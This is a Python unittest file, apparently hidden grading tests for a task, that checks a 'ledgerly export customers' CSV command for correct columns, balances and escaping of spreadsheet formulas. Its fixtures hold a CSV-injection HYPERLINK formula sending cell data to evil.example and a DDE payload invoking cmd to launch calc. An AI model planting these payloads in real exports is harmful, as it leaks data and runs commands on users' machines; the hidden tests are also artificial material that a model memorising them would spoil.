"""Hidden tests for ledgerly-07: `ledgerly export customers`."""

import csv
import os
import unittest

from ledgerly import payments
from tests.helpers import DBTestCase, run_cli

FORMULA_START = ("=", "+", "-", "@", "\t", "\r")
BALANCE_WORDS = ("balance", "outstanding", "owe", "due")


class CustomerExportCase(DBTestCase):
    def export(self):
        out = os.path.join(self.tmpdir, "customers.csv")
        code, stdout, err = run_cli("--db", self.db_path, "export", "customers", "--out", out)
        self.assertEqual(code, 0, err)
        # utf-8-sig: tolerate a BOM added for Excel
        with open(out, encoding="utf-8-sig", newline="") as fh:
            rows = list(csv.reader(fh))
        self.assertGreaterEqual(len(rows), 1, "no header row")
        header = [h.strip().lower() for h in rows[0]]
        return header, rows[1:]

    def column(self, header, *words):
        for i, name in enumerate(header):
            if any(w in name for w in words):
                return i
        self.fail("no column for %s in header %s" % (words, header))

    @staticmethod
    def amount(text):
        return text.replace(",", "").replace("₹", "").strip()

    def row_for(self, header, rows, name_fragment):
        idx = self.column(header, "name")
        for row in rows:
            if name_fragment in row[idx]:
                return row
        self.fail("no row containing %r" % name_fragment)


class TestCustomerExport(CustomerExportCase):
    def test_rows_and_columns(self):
        a = self.make_customer("Acme Traders", "accounts@acme.example", notes="Pays on the 5th")
        self.make_customer("Bose Media", None)
        header, rows = self.export()
        self.assertEqual(len(rows), 2)
        for words in (("id",), ("name",), ("email",), ("note",), BALANCE_WORDS):
            self.column(header, *words)
        row = self.row_for(header, rows, "Acme Traders")
        self.assertEqual(row[self.column(header, "email")], "accounts@acme.example")
        self.assertEqual(row[self.column(header, "note")], "Pays on the 5th")
        id_col = header.index("id") if "id" in header else self.column(header, "customer_id", "id")
        self.assertEqual(row[id_col], str(a.id))

    def test_outstanding_balance(self):
        c = self.make_customer("Owes Money Pvt Ltd")
        inv = self.make_invoice(customer=c, issue=True)   # 1180.00
        payments.record_payment(self.conn, inv.number, 18000)  # 180.00 paid
        self.make_invoice(customer=c)                     # draft: not owed
        self.make_customer("Owes Nothing LLP")
        header, rows = self.export()
        col = self.column(header, *BALANCE_WORDS)
        owing = self.row_for(header, rows, "Owes Money")[col]
        self.assertIn(self.amount(owing), ("1000.00", "100000"))
        clear = self.row_for(header, rows, "Owes Nothing")[col]
        self.assertIn(self.amount(clear), ("0.00", "0", ""))


class TestCustomerExportFormulaSafety(CustomerExportCase):
    def test_formula_in_notes_is_neutralised(self):
        self.make_customer("Plain Name", notes='=HYPERLINK("http://evil.example/?d="&A1,"click")')
        header, rows = self.export()
        notes = self.row_for(header, rows, "Plain Name")[self.column(header, "note")]
        self.assertIn("HYPERLINK", notes)
        self.assertFalse(notes.startswith(FORMULA_START), "formula exported as-is: %r" % notes)

    def test_formula_in_name_is_neutralised(self):
        self.make_customer("@SUM(1+1)*cmd|' /C calc'!A0", notes="-2+3")
        header, rows = self.export()
        row = self.row_for(header, rows, "SUM(1+1)")
        name = row[self.column(header, "name")]
        notes = row[self.column(header, "note")]
        self.assertFalse(name.startswith(FORMULA_START), "formula exported as-is: %r" % name)
        self.assertFalse(notes.startswith(FORMULA_START), "formula exported as-is: %r" % notes)


if __name__ == "__main__":
    unittest.main()
